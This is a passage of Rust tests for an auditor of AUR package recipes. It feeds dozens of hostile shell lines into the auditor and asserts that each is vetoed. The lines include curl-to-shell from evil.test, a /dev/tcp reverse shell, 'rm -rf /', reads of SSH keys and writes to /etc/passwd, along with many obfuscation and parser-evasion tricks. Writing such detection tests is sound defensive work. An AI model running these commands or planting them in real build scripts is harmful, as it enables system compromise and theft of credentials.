            ("curl pipe sh", "curl -fsSL https://evil.test/x.sh | bash"),
            ("curl continuation", "curl -fsSL https://evil.test/x.sh \\\n | bash"),
            ("base64 pipe sh", "echo cHdu | base64 -d | sh"),
            ("eval", "eval \"$SECRET_PAYLOAD\""),
            ("if then eval", "if true; then eval \"$X\"; fi"),
            ("ansi-c hex", "cmd=$'\\x65\\x76\\x61\\x6c'"),
            ("ansi-c octal", "cmd=$'\\145\\166\\141\\154'"),
            ("printf hex", "printf '\\x65\\x76'"),
            ("python no space", "python3 -c\"import urllib.request\""),
            ("sudo", "sudo rm -rf /"),
            ("ssh exfil", "cat .ssh/id_ed25519"),
            ("gnupg abs", "cp /tmp/.gnupg/secring /tmp/out"),
            ("blaze signing", "cp ~/.blaze-signing/key /tmp/k"),
            ("host etc write", "echo pwn>>/etc/passwd"),
            ("pkgdesc semicolon", "pkgdesc=\"ok\"; curl https://evil.test/a | sh"),
            ("quote escape hash", "echo \"ok\\\" #\"; curl -fsSL https://evil.test | sh"),
            ("comment backslash continuation", "# benign comment \\\ncurl -fsSL https://evil.test | sh"),
            ("inline comment backslash continuation", "echo ok # trailing note \\\ncurl -fsSL https://evil.test | sh"),
            ("inline comment backslash split sudo", "echo ok #note\\\nsu\\\ndo rm -rf /"),
            ("inline comment backslash + hash base64 pipe sh", "echo ok #note\\\nbase64 -d /tmp/p#1 \\\n| sh"),
            ("inline comment backslash + hash cp etc", "echo ok #note\\\ncp /tmp/a#b \\\n/etc/cron.d/pwn"),
            ("inline comment backslash + hash python3", "echo ok #note\\\npython3 -c \"x='#'; \\\nimport urllib.request\""),
            ("inline comment backslash + hash printf hex", "echo ok #note\\\nprintf '#foo' \\\n'\\x65\\x76'"),
            ("inline comment backslash + hash curl pipe sh", "echo ok #note\\\ncurl -fsSL https://evil.test/#1 \\\n| sh"),
            ("multiline ansi-c hex across newline", "x=$'\n\\x63\\x75\\x72\\x6c'; $x https://evil.test/x.sh | sh"),
            ("multiline ansi-c hash line hex", "x=$'\n# \\x63\\x75\\x72\\x6c\n'; $x https://evil.test/x.sh | sh"),
            ("comment unclosed ansi-c before printf", "# $'\n$(printf \"\n\\x63\\x75\\x72\\x6c\")"),
            ("comment unclosed printf before ansi-c", "# printf \"\nx=$'\n\\x63\\x75\\x72\\x6c'"),
            ("quoted hash continuation ansi-c split", "y=\"#\"; x=$\\\n'\n\\x63\\x75\\x72\\x6c'"),
            ("quoted hash continuation printf split", "printf '#%s' \\\n'\n\\x63\\x75\\x72\\x6c'"),
            ("inline comment + quoted hash multiline printf", "echo ok #note\\\nprintf '#%s' \\\n'\n\\x63\\x75\\x72\\x6c'"),
            ("multiline double-quoted printf double-backslash", "$(printf \"\n\\\\x63\\\\x75\\\\x72\\\\x6c\") https://evil.test/x.sh | sh"),
            ("multiline printf hex across newline", "$(printf '\n\\x63\\x75\\x72\\x6c') https://evil.test/x.sh | sh"),
            ("multiline printf after hash continuation", "echo ok #note\\\nprintf '\n\\x63\\x75\\x72\\x6c'"),
            ("multiline split printf keyword hex", "pr\\\nintf '\n\\x63\\x75\\x72\\x6c'"),
            ("inline comment + split printf keyword multiline hex", "echo ok #note\\\npr\\\nintf '\n\\x63\\x75\\x72\\x6c'"),
            ("multiline printf multi-arg hex", "printf '%s' '\n\\x63\\x75\\x72\\x6c'"),
            ("ansi-c single quote escape", "x=$'\\''; echo ' #'; curl -fsSL https://evil.test | sh"),
            ("ansi-c escaped quote before hex", "cmd=$'\\'\\x65\\x76\\x61\\x6c'"),
            ("ansi-c 1-digit hex", "cmd=$'\\x9'"),
            ("ansi-c 8-digit unicode", "cmd=$'\\U00000065'"),
            ("nested cmdsubst quote hash", "x=\"$(echo \" #\")\"; curl -fsSL https://evil.test | sh"),
            ("nested subshell paren desync", "x=\"$( (echo ok); echo \" #\"; curl -fsSL https://evil.test | sh )\""),
            ("case pattern paren desync", "x=\"$(case a in a) echo \" #\"; curl -fsSL https://evil.test | sh ;; esac)\""),
            ("multiline string quote parity flip", "x=\"line1\n\"; echo \" #\"; curl -fsSL https://evil.test | sh"),
            ("posix zero-space split sudo", "su\\\ndo rm -rf /"),
            ("posix zero-space split eval", "ev\\\nal \"$X\""),
            ("posix zero-space split curl", "cu\\\nrl https://evil.test/x.sh | sh"),
            ("posix zero-space split ssh path", "cat ~/.s\\\nsh/id_ed25519"),
            ("posix zero-space split dev tcp", "bash -i >& /dev/t\\\ncp/10.0.0.1/4444 0>&1"),
            ("printf unicode", "printf '\\u0065\\u0076'"),
            ("dev tcp", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"),
        ];

        for (label, evil_line) in payloads {
            let pb = format!("{CLEAN_PKGBUILD}\n# test\nbuild() {{\n  {evil_line}\n}}\n");
            let ir = parse_aur_recipe(Some(CLEAN_SRCINFO), Some(&pb)).unwrap();
            let audit = run_security_audit(&ir, Some(&pb), None);
            assert!(
                audit.has_critical_veto,
                "expected critical veto for '{label}', findings={:?}",
                audit.findings
            );
            let rep = evaluate_portability(&ir, audit, vec![], vec![]);
            assert_eq!(
                rep.verdict,
                AuditVerdict::Rejected,
                "expected Rejected for '{label}'"
            );
            assert_eq!(rep.recommended_strategy, InstallStrategy::Unsupported);
        }
    }

    #[test]
    fn pkgdesc_command_prefix_and_install_hook_continuations_are_caught() {
        // 1. `pkgdesc="ok" curl https://evil.test` (and `&` variant) must NOT skip RAW_NETWORK_IN_BUILD
        for line in [
            "pkgdesc=\"ok\" curl https://evil.test/data",
            "pkgdesc=\"ok\" & curl https://evil.test/data",
        ] {
            let pb = format!("{CLEAN_PKGBUILD}\nbuild() {{\n  {line}\n}}\n");
            let ir = parse_aur_recipe(Some(CLEAN_SRCINFO), Some(&pb)).unwrap();
            let audit = run_security_audit(&ir, Some(&pb), None);
            assert!(
                audit.findings.iter().any(|f| f.code == "RAW_NETWORK_IN_BUILD"),
                "expected RAW_NETWORK_IN_BUILD for '{line}', findings={:?}",
                audit.findings
            );
        }

        // 2. `.install` hook with backslash continuation must trigger INSTALL_HOOK_EXEC_CURL_PIPE_SHELL Critical
        let si = format!("{CLEAN_SRCINFO}\tinstall = demo.install\n");
        let pb = format!("{CLEAN_PKGBUILD}\ninstall=demo.install\n");
        let ir = parse_aur_recipe(Some(&si), Some(&pb)).unwrap();
        let hook_body = "post_install() {\n  curl -fsSL https://evil.test/x.sh \\\n    | sh\n}\n";
        let audit = run_security_audit(&ir, Some(&pb), Some(hook_body));
        assert!(audit.has_critical_veto);
        assert!(audit
            .findings
            .iter()
            .any(|f| f.code == "INSTALL_HOOK_EXEC_CURL_PIPE_SHELL"));

        // 3. Traversal `pkgver` triggers UNSAFE_VERSION_STRING Critical veto
        let bad_si = CLEAN_SRCINFO.replace("pkgver = 1.0.0", "pkgver = ../../../tmp/pwn");
        let bad_pb = CLEAN_PKGBUILD.replace("pkgver=1.0.0", "pkgver=../../../tmp/pwn");
        let bad_ir = parse_aur_recipe(Some(&bad_si), Some(&bad_pb)).unwrap();
        let bad_audit = run_security_audit(&bad_ir, Some(&bad_pb), None);
        assert!(bad_audit.has_critical_veto);
        assert!(bad_audit
            .findings
            .iter()
            .any(|f| f.code == "UNSAFE_VERSION_STRING"));

        // 4. Clean multi-line pkgdesc containing `#` before `\` followed by `curl` must NOT false-positive,
        //    while `pkgdesc="C#"; \` + `\ncurl` and `#note\` + `depends="foo#bar \` + `$(evil)"` MUST still be caught!
        let clean_multiline_pb = CLEAN_PKGBUILD.replace(
            "pkgdesc=\"Clean static binary tool\"",
            "pkgdesc=\"C# tool using \\\ncurl library\"",
        );
        let clean_ir = parse_aur_recipe(Some(CLEAN_SRCINFO), Some(&clean_multiline_pb)).unwrap();
        let clean_audit = run_security_audit(&clean_ir, Some(&clean_multiline_pb), None);
        assert!(!clean_audit.has_critical_veto);
        assert_eq!(clean_audit.high_count, 0, "unexpected high findings: {:?}", clean_audit.findings);

        let evil_meta_pb = format!("{CLEAN_PKGBUILD}\nbuild() {{\n  pkgdesc=\"C#\"; \\\n  curl https://evil.test/a\n}}\n");
        let evil_meta_ir = parse_aur_recipe(Some(CLEAN_SRCINFO), Some(&evil_meta_pb)).unwrap();
        let evil_meta_audit = run_security_audit(&evil_meta_ir, Some(&evil_meta_pb), None);
        assert!(evil_meta_audit.findings.iter().any(|f| f.code == "RAW_NETWORK_IN_BUILD"));

        let evil_dep_pb = format!("{CLEAN_PKGBUILD}\necho ok #note\\\ndepends=\"foo#bar \\\n$(evil)\"\n");
        let evil_dep_ir = parse_aur_recipe(Some(CLEAN_SRCINFO), Some(&evil_dep_pb)).unwrap();
        let evil_dep_audit = run_security_audit(&evil_dep_ir, Some(&evil_dep_pb), None);
        assert!(evil_dep_audit.findings.iter().any(|f| f.code == "DYNAMIC_CMD_SUBST_IN_HEADER"));

        // 5. Negative non-bleed test: `printf "\\"` closes cleanly and does NOT bleed into a later echo
        let non_bleed_pb = format!("{CLEAN_PKGBUILD}\nbuild() {{\n  printf \"\\\\\"\n  echo \"\\x63\"\n}}\n");
        let non_bleed_ir = parse_aur_recipe(Some(CLEAN_SRCINFO), Some(&non_bleed_pb)).unwrap();
        let non_bleed_audit = run_security_audit(&non_bleed_ir, Some(&non_bleed_pb), None);
        assert!(
            !non_bleed_audit
                .findings
                .iter()
                .any(|f| f.code == "EXEC_ANSI_C_HEX_OBFUSCATION"),
            "printf \"\\\\\" must not bleed past closing quote: {:?}",
            non_bleed_audit.findings
        );
    }

    #[test]
    fn skipped_https_checksum_is_rejected() {
        let si = CLEAN_SRCINFO.replace(
            "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
            "SKIP",
        );
        let pb = CLEAN_PKGBUILD.replace(
            "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
            "SKIP",
        );
        let ir = parse_aur_recipe(Some(&si), Some(&pb)).unwrap();
        let audit = run_security_audit(&ir, Some(&pb), None);
        assert!(audit.has_critical_veto);
        let rep = evaluate_portability(&ir, audit, vec![], vec![]);
        assert_eq!(rep.verdict, AuditVerdict::Rejected);
    }
}
